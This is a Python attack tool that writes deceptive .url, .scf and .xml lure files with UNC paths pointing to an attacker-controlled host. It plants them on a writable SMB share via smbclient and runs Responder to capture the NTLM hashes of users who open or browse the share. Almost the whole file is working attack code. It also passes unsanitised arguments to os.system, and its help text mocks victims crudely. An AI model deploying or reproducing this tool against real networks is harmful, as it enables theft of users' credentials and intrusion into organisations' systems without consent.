#!/usr/bin/env python3

# Created By: Sayan Ray [@Smitzz0]

# MIT License

# Copyright (c) 2025 Sayan Ray

# Permission is hereby granted, free of charge, to any person obtaining a copy
# of this software and associated documentation files (the "Software"), to deal
# in the Software without restriction, including without limitation the rights
# to use, copy, modify, merge, publish, distribute, sublicense, and/or sell
# copies of the Software, and to permit persons to whom the Software is
# furnished to do so, subject to the following conditions:

# The above copyright notice and this permission notice shall be included in all
# copies or substantial portions of the Software.

# THE SOFTWARE IS PROVIDED "AS IS", WITHOUT WARRANTY OF ANY KIND, EXPRESS OR
# IMPLIED, INCLUDING BUT NOT LIMITED TO THE WARRANTIES OF MERCHANTABILITY,
# FITNESS FOR A PARTICULAR PURPOSE AND NONINFRINGEMENT. IN NO EVENT SHALL THE
# AUTHORS OR COPYRIGHT HOLDERS BE LIABLE FOR ANY CLAIM, DAMAGES OR OTHER
# LIABILITY, WHETHER IN AN ACTION OF CONTRACT, TORT OR OTHERWISE, ARISING FROM,
# OUT OF OR IN CONNECTION WITH THE SOFTWARE OR THE USE OR OTHER DEALINGS IN THE
# SOFTWARE.

import os
import sys
import argparse

class Poisoner:
	def __init__(self, args):
		self.args = args
		self.lhost = args.lhost

	def url(self):
		template = f"""
[InternetShortcut]\n
URL=sucker\n
WorkingDirectory=sucker\n
IconFile=\\\\{self.lhost}\\%USERNAME%.icon\n
IconIndex=1
""".strip("\n")
		open("Promotion_List.url", "w").write(template)
		return "Promotion_List.url"

	def scf(self):
		template = f"""
[Shell]\n
Command=2\n
IconFile=\\\\{self.lhost}\\tools\\Confidential_Reports.ico\n
[Taskbar]\n
Command=ToggleDesktop
""".strip("\n")
		open("Confidential_Reports.scf", "w").write(template)
		return "Confidential_Reports.scf"

	def xml(self):
		template = f"""
("<?xml version='1.0' encoding='UTF-8' standalone='yes'?>\n"
	"<?mso-application progid='Word.Document'?>\n"
	"<?xml-stylesheet type='text/xsl' href='\\\\{self.lhost}\\Holiday_Allowance_2025.xsl' ?>")
""".strip("\n")
		open("Holiday_Allowance_2025.xml", "w").write(template)
		return "Holiday_Allowance_2025.xml"

	def upload(self, files: list):
		print("[+] Uploading malicious files ...")
		basecmd = f"smbclient //{self.args.rhost}/{self.args.share}"

		put_prefix =  " -c '"
		put = ""
		for file in files:
			put += f"put {file};"
		put += "'"

		if self.args.user and self.args.passwd:
			basecmd += f" -U '{self.args.user}' -P '{self.args.passwd}'"
		if self.args.other:
			put_prefix += f"cd {self.args.other};"

		cmd = basecmd + put_prefix + put
		os.system(cmd)

	def run(self):
		os.system(f"sudo responder -I {self.args.iface} -wv")

	def cleanup(self):
		try:
			os.remove("Holiday_Allowance_2025.xml")
		except:
			pass
		try:
			os.remove("Confidential_Reports.scf")
		except:
			pass
		try:
			os.remove("Promotion_List.url")
		except:
			pass

		print("[+] Cleaned up!")

	def poison(self):
		if self.args.poison == "url":
			file = self.url()
			self.upload([file])

		elif self.args.poison == "scf":
			file = self.scf()
			self.upload([file])

		elif self.args.poison == "xml":
			file = self.xml()
			self.upload([file])

		else:
			file1 = self.url()
			file2 = self.scf()
			file3 = self.xml()

			self.upload([file1, file2, file3])

		self.run()
		self.cleanup()

def args():
	parser = argparse.ArgumentParser(description = "SMB-OpenFuck - Fuck stupid users who read files from writable SMB shares.", usage = "smb-openfuck.py -r [rhost] -l [lhost] -d [domain] -i [interface] -s [share] -o [sub-folder] -U [username] -P [password] -p <poison options>", formatter_class = argparse.ArgumentDefaultsHelpFormatter, epilog = """Example: smb-openfuck.py -r 10.10.41.4 -l 10.10.41.5 -d porn.hub -i tun1 -s fuckshare -U 'mobby' -P 'fuckingdick!' -p all """)

	parser.add_argument("-r", "--rhost", help = "RHOST", metavar = "", required = True)
	parser.add_argument("-l", "--lhost", help = "LHOST", metavar = "", required = True)
	parser.add_argument("-d", "--domain", help = "Domain", metavar = "")
	parser.add_argument("-i", "--iface", help = "Interface", metavar = "", required = True)
	parser.add_argument("-s", "--share", help = "Share name", metavar = "", required = True)
	parser.add_argument("-o", "--other", help = "Other share sub-folder if not in root folder", metavar = "")
	parser.add_argument("-U", "--user", help = "Username", metavar = "")
	parser.add_argument("-P", "--pass", help = "Password", dest = "passwd", metavar = "")
	parser.add_argument("-p", "--poison", help = "Poison Options [url / scf / xml / all]", required = True, choices = ["url", "scf", "xml", "all"], metavar = "")

	args = parser.parse_args(args=None if sys.argv[1:] else ["--help"])

	if (not (args.user and args.passwd) and (args.user or args.passwd)):
		print("[-] Username and Password - both needed.")
		exit(-1)

	return args

if __name__ == '__main__':
	args = args()
	poisoner = Poisoner(args)
	poisoner.poison()